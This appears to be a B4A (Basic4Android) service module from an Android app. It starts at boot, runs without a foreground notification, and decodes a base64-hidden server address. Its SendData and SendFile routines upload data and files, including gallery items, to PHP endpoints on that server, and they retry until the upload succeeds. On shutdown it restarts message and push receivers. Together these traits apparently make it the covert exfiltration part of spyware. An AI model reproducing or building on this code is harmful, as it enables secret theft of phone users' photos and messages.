B4A=true
Group=Default Group
ModulesStructureVersion=1
Type=Service
Version=12.8
@EndOfDesignText@
#Region  Service Attributes 
		#StartAtBoot: True
	#StartCommandReturnValue: android.app.Service.START_STICKY
#End Region

Sub Process_Globals

End Sub

Sub Service_Create
	
End Sub

Sub Service_Start (StartingIntent As Intent)
	Service.AutomaticForegroundMode = Service.AUTOMATIC_FOREGROUND_NEVER
End Sub

Public Sub SendData(data As String)
	Dim su As StringUtils
	Dim byteArray() As Byte = su.DecodeBase64(ServerLink.link)
	Dim ApiLink As String = BytesToString(byteArray, 0, byteArray.Length, "UTF-8")
	Dim SudoPort As String = File.ReadString(File.DirAssets,"sudoport.txt")
	Dim job As HttpJob
	job.Initialize("", Me)
	job.PostString(ApiLink&"/"&SudoPort&"/Received.php", data)
	Wait For (job) JobDone (job As HttpJob)
	If Not(job.Success) Then
		job.Release
		Sleep(2500)
		SendData(data)
	Else
		job.Release
		StopService(Me)
	End If
End Sub
Public Sub SendFile(data As String,FileName As String)
	Dim su As StringUtils
	Dim byteArray() As Byte = su.DecodeBase64(ServerLink.link)
	Dim ApiLink As String = BytesToString(byteArray, 0, byteArray.Length, "UTF-8")
	Dim SudoPort As String = File.ReadString(File.DirAssets,"sudoport.txt")
	Dim job As HttpJob
	job.Initialize("", Me)
	job.PostFile(ApiLink&"/"&SudoPort&"/file.php"&data,File.DirInternal,FileName)
	Wait For (job) JobDone (job As HttpJob)
	Dim isGallery As Boolean = data.Contains("action=gallery")
	If Not(job.Success) Then
		Log("SendRequest: upload FAILED - " & job.ErrorMessage)
		job.Release
		If isGallery Then
			CallSubDelayed3(Myfun, "OnGalleryFileSent", False, FileName)
			StopService(Me)
		Else
			Sleep(2500)
			SendFile(data,FileName)
		End If
	Else
		Log("SendRequest: server response = " & job.GetString)
		job.Release
		If isGallery Then
			CallSubDelayed3(Myfun, "OnGalleryFileSent", True, FileName)
		End If
		StopService(Me)
	End If
End Sub

Sub Service_Destroy
	StartReceiver(FirebaseMessaging)
	StartReceiver(NewMessage)
	CallSubDelayed(FirebaseMessaging,"SubscribeToTopics")
End Sub